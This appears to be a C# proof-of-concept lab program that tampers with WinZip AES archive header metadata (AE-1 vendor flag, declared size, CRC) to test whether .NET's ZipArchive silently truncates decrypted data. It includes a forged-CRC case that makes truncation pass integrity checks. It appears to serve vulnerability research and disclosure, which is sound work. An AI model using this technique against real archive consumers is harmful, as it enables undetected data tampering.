// V4-H072 inert synthetic lab: WinZip AES AE-1 header-metadata truncation on served .NET 11.
// No network, no external targets, no real credentials. One archive built in memory.
using System;
using System.Buffers.Binary;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Text;
using System.Threading.Tasks;

static class Lab
{
    const string Password = "inert-lab-password";
    const int PayloadLen = 65536;

    static byte[] s_plaintext = Array.Empty<byte>();

    static void Main()
    {
        Console.WriteLine($"runtime={Environment.Version} os={System.Runtime.InteropServices.RuntimeInformation.OSDescription}");
        Console.WriteLine($"assembly={typeof(ZipArchive).Assembly.Location}");
        Console.WriteLine($"assembly_version={typeof(ZipArchive).Assembly.GetName().Version}");
        Console.WriteLine($"file_version={System.Diagnostics.FileVersionInfo.GetVersionInfo(typeof(ZipArchive).Assembly.Location).FileVersion}");

        s_plaintext = new byte[PayloadLen];
        new Random(1234).NextBytes(s_plaintext);

        byte[] aes = BuildArchive(ZipEncryptionMethod.Aes256);
        byte[] plain = BuildArchive(ZipEncryptionMethod.None);

        Console.WriteLine("--- archive metadata sanity ---");
        Console.WriteLine($"aes_len={aes.Length} plain_len={plain.Length}");
        {
            using var z = new ZipArchive(new MemoryStream(aes), ZipArchiveMode.Read);
            var e = z.Entries[0];
            Console.WriteLine($"aes_entry name={e.FullName} len={e.Length} compressed={e.CompressedLength}");
        }

        Console.WriteLine("--- only-metadata-edited offsets (original vs tampered) ---");
        PrintDiff("vendor_only", aes, SetVendor(aes, 1));
        PrintDiff("ae1_size0", aes, SetSize(SetVendor(aes, 1), 0));
        PrintDiff("ae1_size0_crc0", aes, SetCrc(SetSize(SetVendor(aes, 1), 0), 0));
        PrintDiff("ae2_size0", aes, SetSize(aes, 0));

        Console.WriteLine("--- stream reads (same password) ---");
        Run("ae2_untouched", aes, enc: true);
        Run("ae2_size0_fixedpath", SetSize(aes, 0), enc: true);
        Run("ae1_vendor_only", SetVendor(aes, 1), enc: true);
        Run("ae1_size0_crc_original", SetSize(SetVendor(aes, 1), 0), enc: true);
        Run("ae1_size0_crc0", SetCrc(SetSize(SetVendor(aes, 1), 0), 0), enc: true);
        Run("ae1_size128_crc0_control", SetSize(SetVendor(aes, 1), 128), enc: true);
        Run("ae1_size1024_crc0_control", SetSize(SetVendor(aes, 1), 1024), enc: true);
        Run("unencrypted_size0_crc_original", SetSize(plain, 0), enc: false);
        Run("ae1_trunc1024_matching_crc", TruncateWithCrc(SetVendor(aes, 1), 1024), enc: true);

        Console.WriteLine("--- async read path (ae1_size0_crc0) ---");
        RunAsync("ae1_size0_crc0_async", SetCrc(SetSize(SetVendor(aes, 1), 0), 0), enc: true).GetAwaiter().GetResult();

        Console.WriteLine("--- ZipFile.ExtractToDirectory(ZipExtractionOptions) ---");
        Extract("ae2_untouched", aes);
        Extract("ae1_size0_crc0", SetCrc(SetSize(SetVendor(aes, 1), 0), 0));
        Extract("ae2_size0_fixedpath", SetSize(aes, 0));
        Extract("unencrypted_size0_crc_original", SetSize(plain, 0), enc: false);

        Console.WriteLine("--- done ---");
    }

    static byte[] BuildArchive(ZipEncryptionMethod enc)
    {
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
        {
            ZipArchiveEntry e = enc == ZipEncryptionMethod.None
                ? zip.CreateEntry("data.bin", CompressionLevel.Optimal)
                : zip.CreateEntry("data.bin", CompressionLevel.Optimal, Password, enc);
            using Stream s = enc == ZipEncryptionMethod.None ? e.Open() : e.Open(Password);
            s.Write(s_plaintext);
        }
        return ms.ToArray();
    }

    // Set the declared uncompressed size in both local and central headers.
    static byte[] SetSize(byte[] zip, uint value)
    {
        byte[] b = (byte[])zip.Clone();
        int lh = FindLocal(b);
        int cd = CentralDirectory(b);
        BinaryPrimitives.WriteUInt32LittleEndian(b.AsSpan(lh + 22), value);
        BinaryPrimitives.WriteUInt32LittleEndian(b.AsSpan(cd + 24), value);
        return b;
    }

    // Set the CRC32 in both local and central headers.
    static byte[] SetCrc(byte[] zip, uint newValue)
    {
        byte[] b = (byte[])zip.Clone();
        int lh = FindLocal(b);
        int cd = CentralDirectory(b);
        BinaryPrimitives.WriteUInt32LittleEndian(b.AsSpan(lh + 14), newValue);
        BinaryPrimitives.WriteUInt32LittleEndian(b.AsSpan(cd + 16), newValue);
        return b;
    }

    // Set the WinZip AES vendor version (1 = AE-1, 2 = AE-2) in the central-directory 0x9901 field.
    static byte[] SetVendor(byte[] zip, ushort version)
    {
        byte[] b = (byte[])zip.Clone();
        int cd = CentralDirectory(b);
        int nameLen = BinaryPrimitives.ReadUInt16LittleEndian(b.AsSpan(cd + 28));
        int extraLen = BinaryPrimitives.ReadUInt16LittleEndian(b.AsSpan(cd + 30));
        int pos = cd + 46 + nameLen;
        int end = pos + extraLen;
        while (pos + 4 <= end)
        {
            ushort tag = BinaryPrimitives.ReadUInt16LittleEndian(b.AsSpan(pos));
            ushort size = BinaryPrimitives.ReadUInt16LittleEndian(b.AsSpan(pos + 2));
            if (tag == 0x9901)
            {
                BinaryPrimitives.WriteUInt16LittleEndian(b.AsSpan(pos + 4), version);
                return b;
            }
            pos += 4 + size;
        }
        throw new InvalidDataException("0x9901 AES extra field not found in central directory");
    }

    // AE-1 with declared size N and CRC = CRC32(plaintext prefix N): silent truncation to N.
    static byte[] TruncateWithCrc(byte[] zip, int n)
    {
        uint crc = Crc32(s_plaintext.AsSpan(0, n));
        byte[] b = SetSize(zip, (uint)n);
        int lh = FindLocal(b);
        int cd = CentralDirectory(b);
        BinaryPrimitives.WriteUInt32LittleEndian(b.AsSpan(lh + 14), crc);
        BinaryPrimitives.WriteUInt32LittleEndian(b.AsSpan(cd + 16), crc);
        return b;
    }

    static void Run(string label, byte[] zip, bool enc)
    {
        string result;
        long declared;
        try
        {
            using var src = new MemoryStream(zip);
            using var z = new ZipArchive(src, ZipArchiveMode.Read);
            ZipArchiveEntry e = z.Entries[0];
            declared = e.Length;
            using var dst = new MemoryStream();
            using (Stream s = enc ? e.Open(Password) : e.Open())
            {
                s.CopyTo(dst);
            }
            byte[] got = dst.ToArray();
            result = got.Length == s_plaintext.Length && got.AsSpan().SequenceEqual(s_plaintext)
                ? "SAME_AS_ORIGINAL"
                : got.Length < s_plaintext.Length && got.AsSpan().SequenceEqual(s_plaintext.AsSpan(0, got.Length))
                    ? $"TRUNCATED_PREFIX({got.Length})"
                    : $"DIFFERENT({got.Length})";
            Console.WriteLine($"case={label} declaredLen={declared} read={got.Length} error=NONE outcome={result}");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"case={label} declaredLen=- read=- error={ex.GetType().Name}: {Clean(ex.Message)}");
        }
    }

    static async Task RunAsync(string label, byte[] zip, bool enc)
    {
        try
        {
            using var src = new MemoryStream(zip);
            using var z = new ZipArchive(src, ZipArchiveMode.Read);
            ZipArchiveEntry e = z.Entries[0];
            long declared = e.Length;
            using var dst = new MemoryStream();
            using (Stream s = enc ? e.Open(Password) : e.Open())
            {
                await s.CopyToAsync(dst);
            }
            byte[] got = dst.ToArray();
            string outcome = got.Length == s_plaintext.Length && got.AsSpan().SequenceEqual(s_plaintext)
                ? "SAME_AS_ORIGINAL"
                : got.Length < s_plaintext.Length && got.AsSpan().SequenceEqual(s_plaintext.AsSpan(0, got.Length))
                    ? $"TRUNCATED_PREFIX({got.Length})"
                    : $"DIFFERENT({got.Length})";
            Console.WriteLine($"case={label} declaredLen={declared} read={got.Length} error=NONE outcome={outcome}");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"case={label} declaredLen=- read=- error={ex.GetType().Name}: {Clean(ex.Message)}");
        }
    }

    static void Extract(string label, byte[] zip, bool enc = true)
    {
        string dir = Path.Combine(Path.GetTempPath(), "v4h072-" + Guid.NewGuid().ToString("N"));
        string archivePath = Path.Combine(dir, "in.zip");
        string outDir = Path.Combine(dir, "out");
        try
        {
            Directory.CreateDirectory(dir);
            File.WriteAllBytes(archivePath, zip);
            try
            {
                if (enc)
                {
                    ZipFile.ExtractToDirectory(archivePath, outDir, new ZipExtractionOptions { Password = Password.AsMemory() });
                }
                else
                {
                    ZipFile.ExtractToDirectory(archivePath, outDir);
                }
                string file = Path.Combine(outDir, "data.bin");
                long onDisk = File.Exists(file) ? new FileInfo(file).Length : -1;
                Console.WriteLine($"extract={label} returned=NORMAL fileBytes={onDisk}");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"extract={label} returned=THROW error={ex.GetType().Name}: {Clean(ex.Message)}");
            }
        }
        finally
        {
            try { Directory.Delete(dir, recursive: true); } catch { }
        }
    }

    static void PrintDiff(string label, byte[] a, byte[] b)
    {
        var offs = new System.Collections.Generic.List<int>();
        int n = Math.Min(a.Length, b.Length);
        for (int i = 0; i < n; i++) if (a[i] != b[i]) offs.Add(i);
        Console.WriteLine($"diff={label} lenA={a.Length} lenB={b.Length} changed={offs.Count} offsets=[{string.Join(",", offs.Take(24))}{(offs.Count > 24 ? ",..." : "")}]");
    }

    static int FindLocal(byte[] b)
    {
        for (int i = 0; i + 4 <= b.Length; i++)
        {
            if (b[i] == 0x50 && b[i + 1] == 0x4B && b[i + 2] == 0x03 && b[i + 3] == 0x04) return i;
        }
        throw new InvalidDataException("local header not found");
    }

    static int CentralDirectory(byte[] b)
    {
        for (int i = b.Length - 22; i >= 0; i--)
        {
            if (b[i] == 0x50 && b[i + 1] == 0x4B && b[i + 2] == 0x05 && b[i + 3] == 0x06)
                return BinaryPrimitives.ReadInt32LittleEndian(b.AsSpan(i + 16));
        }
        throw new InvalidDataException("EOCD not found");
    }

    static string Clean(string s) => s.Replace('\r', ' ').Replace('\n', ' ');

    static uint Crc32(ReadOnlySpan<byte> data)
    {
        uint crc = 0xFFFFFFFF;
        foreach (byte x in data)
        {
            crc ^= x;
            for (int i = 0; i < 8; i++)
                crc = (crc >> 1) ^ (0xEDB88320u & (uint)(-(int)(crc & 1)));
        }
        return ~crc;
    }
}
